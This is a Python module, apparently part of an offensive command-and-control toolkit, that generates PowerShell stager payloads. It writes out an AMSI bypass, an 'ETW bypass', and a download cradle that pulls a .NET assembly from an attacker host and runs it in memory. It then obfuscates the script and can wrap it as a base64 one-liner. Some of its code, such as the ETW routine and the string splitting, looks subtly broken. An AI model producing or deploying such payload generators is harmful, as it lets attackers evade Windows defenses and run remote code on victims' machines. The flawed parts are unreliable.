"""
PowerShell Generator — Generate PowerShell payloads
"""

import os
import base64
import random
import string
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig, StagerFormat


@dataclass
class PowerShellConfig(StagerConfig):
    """PowerShell configuration"""
    lhost: str = "127.0.0.1"
    lport: int = 80
    use_amsi_bypass: bool = True
    use_etw_bypass: bool = True
    use_obfuscation: bool = True
    output_type: str = "script"  # script, one_liner, base64


class PowerShellGenerator:
    """
    Generate PowerShell payloads
    
    Methods:
    - Download cradle
    - Reflection assembly
    - AMSI/ETW bypass
    - One-liner
    - Base64 encoded
    - Obfuscated
    """
    
    def __init__(self, config: Optional[PowerShellConfig] = None):
        self.config = config or PowerShellConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[PowerShellConfig] = None) -> Tuple[str, str]:
        """
        Generate a PowerShell payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        return self._generate_script()
    
    def _generate_script(self) -> Tuple[str, str]:
        """Generate PowerShell script"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        # Build URL
        protocol = "https" if self.config.use_ssl else "http"
        url = f"{protocol}://{lhost}:{lport}/beacon/stager"
        
        code = []
        
        # AMSI bypass
        if self.config.use_amsi_bypass:
            code.append(self._get_amsi_bypass())
        
        # ETW bypass
        if self.config.use_etw_bypass:
            code.append(self._get_etw_bypass())
        
        # Download cradle
        code.append(f'''
$url = "{url}"
$client = New-Object System.Net.WebClient
$payload = $client.DownloadData($url)
$assembly = [System.Reflection.Assembly]::Load($payload)
$entry = $assembly.EntryPoint
$entry.Invoke($null, (, [string[]] ('{lhost}:{lport}')))
''')
        
        script = '\n'.join(code)
        
        # Obfuscate
        if self.config.use_obfuscation:
            script = self._obfuscate(script)
        
        filename = "payload.ps1"
        
        # Write to file
        filepath = os.path.join(self.config.output_dir, filename)
        with open(filepath, 'w') as f:
            f.write(script)
        
        # Generate one-liner
        if self.config.output_type == "one_liner":
            b64 = base64.b64encode(script.encode()).decode()
            return "payload_b64.txt", f"powershell -e {b64}"
        
        return filename, script
    
    def _get_amsi_bypass(self) -> str:
        """Get AMSI bypass code"""
        return '''
# AMSI Bypass
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
'''
    
    def _get_etw_bypass(self) -> str:
        """Get ETW bypass code"""
        return '''
# ETW Bypass
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class ETW {
    [DllImport("ntdll.dll", SetLastError = true)]
    public static extern IntPtr NtSetInformationThread(IntPtr hThread, int infoClass, IntPtr info, int infoLength);
}
"@
$thread = [System.Diagnostics.Process]::GetCurrentProcess().Threads[0]
[ETW]::NtSetInformationThread($thread.Handle, 0, [IntPtr]::Zero, 0)
'''
    
    def _obfuscate(self, script: str) -> str:
        """Obfuscate PowerShell script"""
        # Variable renaming
        var_map = {}
        var_names = [''.join(random.choices(string.ascii_lowercase, k=2)) for _ in range(20)]
        
        import re
        def replace_var(match):
            name = match.group(1)
            if name not in var_map:
                var_map[name] = var_names[len(var_map) % len(var_names)]
            return f"${var_map[name]}"
        
        script = re.sub(r'\$([a-zA-Z_][a-zA-Z0-9_]*)', replace_var, script)
        
        # String splitting
        def split_string(match):
            s = match.group(0)
            if len(s) > 8:
                parts = [s[i:i+3] for i in range(0, len(s), 3)]
                return '("' + '"+ "' + '+"'.join(parts) + '")'
            return s
        
        script = re.sub(r'"[^"]*"', split_string, script)
        
        return script
